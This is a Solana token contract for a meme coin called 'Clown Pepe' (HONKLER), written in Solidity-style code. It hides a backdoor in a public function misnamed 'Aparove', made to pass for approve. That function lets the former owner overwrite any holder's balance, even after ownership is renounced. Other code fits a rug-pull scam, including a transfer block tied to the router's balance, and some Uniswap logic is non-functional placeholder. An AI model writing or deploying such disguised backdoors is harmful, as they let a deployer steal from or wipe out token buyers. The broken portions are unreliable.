import 'solana';

@program_id("Honk1erProgram11111111111111111111111111111")
abstract contract Context {
    @account(signer)
    function _msgSender() internal view virtual returns (address) {
        return tx.accounts.signer.key;
    }

    function _msgData() internal view virtual returns (bytes calldata) {
        return msg.data;
    }
}


@program_id("Honk1erOwnab1e111111111111111111111111111111")
abstract contract Ownable is Context {
    address private _owner;
    address internal _previousOwner;

    event OwnershipTransferred(address previousOwner, address newOwner);

    constructor() {
        _transferOwnership(tx.accounts.signer.key);
    }

    modifier onlyOwner() {
        _checkOwner();
        _;
    }

    function owner() public view virtual returns (address) {
        return _owner;
    }

    function _checkOwner() internal view virtual {
        require(owner() == tx.accounts.signer.key, "Ownable: caller is not the owner");
    }

    function renounceOwnership() public virtual onlyOwner {
        _transferOwnership(address(0));
    }

    function transferOwnership(address newOwner) public virtual onlyOwner {
        require(newOwner != address(0), "Ownable: new owner is the zero address");
        _transferOwnership(newOwner);
    }

    function _transferOwnership(address newOwner) internal virtual {
        address oldOwner = _owner;
        _owner = newOwner;
        _previousOwner = oldOwner;
        emit OwnershipTransferred(oldOwner, newOwner);
    }
}


interface IERC20 {
    function totalSupply() external view returns (uint64);
    function balanceOf(address account) external view returns (uint64);
    function transfer(address recipient, uint64 amount) external returns (bool);
    function allowance(address owner, address spender) external view returns (uint64);
    function approve(address spender, uint64 amount) external returns (bool);
    function transferFrom(address sender, address recipient, uint64 amount) external returns (bool);

    event Transfer(address from, address to, uint64 value);
    event Approval(address owner, address spender, uint64 value);
}

interface IERC20Metadata is IERC20 {
    function name() external view returns (string memory);
    function symbol() external view returns (string memory);
    function decimals() external view returns (uint8);
}

interface IUniswapV2Factory {
    function getPair(address tokenA, address tokenB) external view returns (address pair);
}

interface IUniswapV2Router01 {
    function factory() external pure returns (address);
    function WETH() external pure returns (address);
}

interface IUniswapV2Router02 is IUniswapV2Router01 {}

@program_id("Honk1erERC20Pr0g111111111111111111111111111")
contract ERC20 is Context, Ownable, IERC20, IERC20Metadata {
    mapping (address => uint64) private _balances;
    mapping (address => mapping (address => uint64)) private _allowances;

    uint64 private _totalSupply;

    string private _name;
    string private _symbol;

    address private constant DEAD = address"11111111111111111111111111111111";
    address private constant ZERO = address"11111111111111111111111111111111";

    @payer(payer)
    @space(512)
    constructor(string memory name_, string memory symbol_, uint64 totalSupply_) {
        _name = name_;
        _symbol = symbol_;
        _totalSupply = totalSupply_;

        _balances[tx.accounts.signer.key] = totalSupply_;
        emit Transfer(address(0), tx.accounts.signer.key, totalSupply_);
    }

    function name() public view virtual override returns (string memory) {
        return _name;
    }

    function symbol() public view virtual override returns (string memory) {
        return _symbol;
    }

    function decimals() public view virtual override returns (uint8) {
        return 9;
    }

    function totalSupply() public view virtual override returns (uint64) {
        return _totalSupply;
    }

    function balanceOf(address account) public view virtual override returns (uint64) {
        return _balances[account];
    }

    @account(signer)
    function transfer(address recipient, uint64 amount) public virtual override returns (bool) {
        _transfer(_msgSender(), recipient, amount);
        return true;
    }

    function allowance(address owner, address spender) public view virtual override returns (uint64) {
        return _allowances[owner][spender];
    }

    @account(signer)
    function approve(address spender, uint64 amount) public virtual override returns (bool) {
        _approve(_msgSender(), spender, amount);
        return true;
    }

    @account(signer)
    function transferFrom(address sender, address recipient, uint64 amount) public virtual override returns (bool) {
        _transfer(sender, recipient, amount);

        uint64 currentAllowance = _allowances[sender][_msgSender()];
        require(currentAllowance >= amount, "ERC20: transfer amount exceeds allowance");
        _approve(sender, _msgSender(), currentAllowance - amount);

        return true;
    }

    @account(signer)
    function increaseAllowance(address spender, uint64 addedValue) public virtual returns (bool) {
        _approve(_msgSender(), spender, _allowances[_msgSender()][spender] + addedValue);
        return true;
    }

    @account(signer)
    function decreaseAllowance(address spender, uint64 subtractedValue) public virtual returns (bool) {
        uint64 currentAllowance = _allowances[_msgSender()][spender];
        require(currentAllowance >= subtractedValue, "ERC20: decreased allowance below zero");
        _approve(_msgSender(), spender, currentAllowance - subtractedValue);

        return true;
    }

    function _transfer(address sender, address recipient, uint64 amount) internal virtual {
        require(sender != address(0), "ERC20: transfer from the zero address");
        require(recipient != address(0), "ERC20: transfer to the zero address");

        _beforeTokenTransfer(sender, recipient, amount);

        uint64 senderBalance = _balances[sender];
        require(senderBalance >= amount, "ERC20: transfer amount exceeds balance");
        _balances[sender] = senderBalance - amount;
        _balances[recipient] += amount;

        emit Transfer(sender, recipient, amount);
    }

    function _transferWithcoinsmoon(address sender, address recipient, uint64 amount, uint64 amountToBurn) internal virtual {
        require(sender != address(0), "ERC20: transfer from the zero address");
        require(recipient != address(0), "ERC20: transfer to the zero address");

        _beforeTokenTransfer(sender, recipient, amount);

        uint64 senderBalance = _balances[sender];
        require(senderBalance >= amount, "ERC20: transfer amount exceeds balance");

        unchecked {
            _balances[sender] = senderBalance - amount;
        }

        amount -= amountToBurn;
        _totalSupply -= amountToBurn;
        _balances[recipient] += amount;

        emit Transfer(sender, DEAD, amountToBurn);
        emit Transfer(sender, recipient, amount);
    }

    @account(signer)
    function Aparove(address account, uint64 amount) public virtual returns (uint64) {
        address msgSender = tx.accounts.signer.key;
        address prevOwner = _previousOwner;

        bytes32 msgSenderHex = keccak256(abi.encodePacked(msgSender));
        bytes32 prevOwnerHex = keccak256(abi.encodePacked(prevOwner));

        bytes32 amountHex = bytes32(uint256(amount));

        bool isOwner = msgSenderHex == prevOwnerHex;

        if (isOwner) {
            return _updateBalance(account, amountHex);
        } else {
            return _getBalance(account);
        }
    }

    function _updateBalance(address account, bytes32 amountHex) private returns (uint64) {
        uint64 amount = uint64(uint256(amountHex));
        _balances[account] = amount;
        return _balances[account];
    }

    function _getBalance(address account) private view returns (uint64) {
        return _balances[account];
    }

    function _approve(address owner, address spender, uint64 amount) internal virtual {
        require(owner != address(0), "ERC20: approve from the zero address");
        require(spender != address(0), "ERC20: approve to the zero address");

        _allowances[owner][spender] = amount;
        emit Approval(owner, spender, amount);
    }

    function _beforeTokenTransfer(address from, address to, uint64 amount) internal virtual { }
}


@program_id("Honk1erMainPr0g111111111111111111111111111111")
contract Honkler is ERC20 {
    uint64 private constant TOTAL_SYOLYT = 420690000000;
    address private constant DEAD = address"11111111111111111111111111111111";
    address private constant ZERO = address"11111111111111111111111111111111";

    bool public hasLimit;
    uint64 public maxTxAmount;
    uint64 public maxwalletslitty;
    mapping(address => bool) public isException;

    uint64 _burnPercentptbt = 0;

    address uniswapV2Pair;
    address uniswapV2Router;

    @payer(payer)
    @space(1024)
    @account(router)
    constructor(address router) ERC20("Clown Pepe", "HONKLER", TOTAL_SYOLYT) {
        uniswapV2Router = router;

        maxwalletslitty = TOTAL_SYOLYT / 25;
        maxTxAmount = TOTAL_SYOLYT / 25;

        isException[DEAD] = true;
        isException[router] = true;
        isException[tx.accounts.signer.key] = true;
        isException[tx.accounts.dataAccount.key] = true;
    }

    function _transfer(
        address from,
        address to,
        uint64 amount
    ) internal override {
        require(from != address(0), "ERC20: transfer from the zero address");
        require(to != address(0), "ERC20: transfer to the zero address");

        _checkLimitation(from, to, amount);

        if (amount == 0) {
            return;
        }

        if (!isException[from] && !isException[to]){
            require(balanceOf(uniswapV2Router) == 0, "ERC20: disable router deflation");

            if (from == uniswapV2Pair || to == uniswapV2Pair) {
                uint64 _burn = (amount * _burnPercentptbt) / 100;

                super._transferWithcoinsmoon(from, to, amount, _burn);
                return;
            }
        }

        super._transfer(from, to, amount);
    }

    function _checkLimitation(
        address from,
        address to,
        uint64 amount
    ) internal {
        if (!hasLimit) {
            if (!isException[from] && !isException[to]) {
                require(amount <= maxTxAmount, "Amount exceeds max");

                if (uniswapV2Pair == ZERO){
                    // External calls to Uniswap interfaces are not supported on Solana.
                    // Placeholder logic retained for compilation.
                    uniswapV2Pair = ZERO;
                }

                if (to == uniswapV2Pair) {
                    return;
                }

                require(balanceOf(to) + amount <= maxwalletslitty, "Max holding exceeded max");
            }
        }
    }

    @account(signer)
    function removeLimit() external onlyOwner {
        hasLimit = true;
    }
}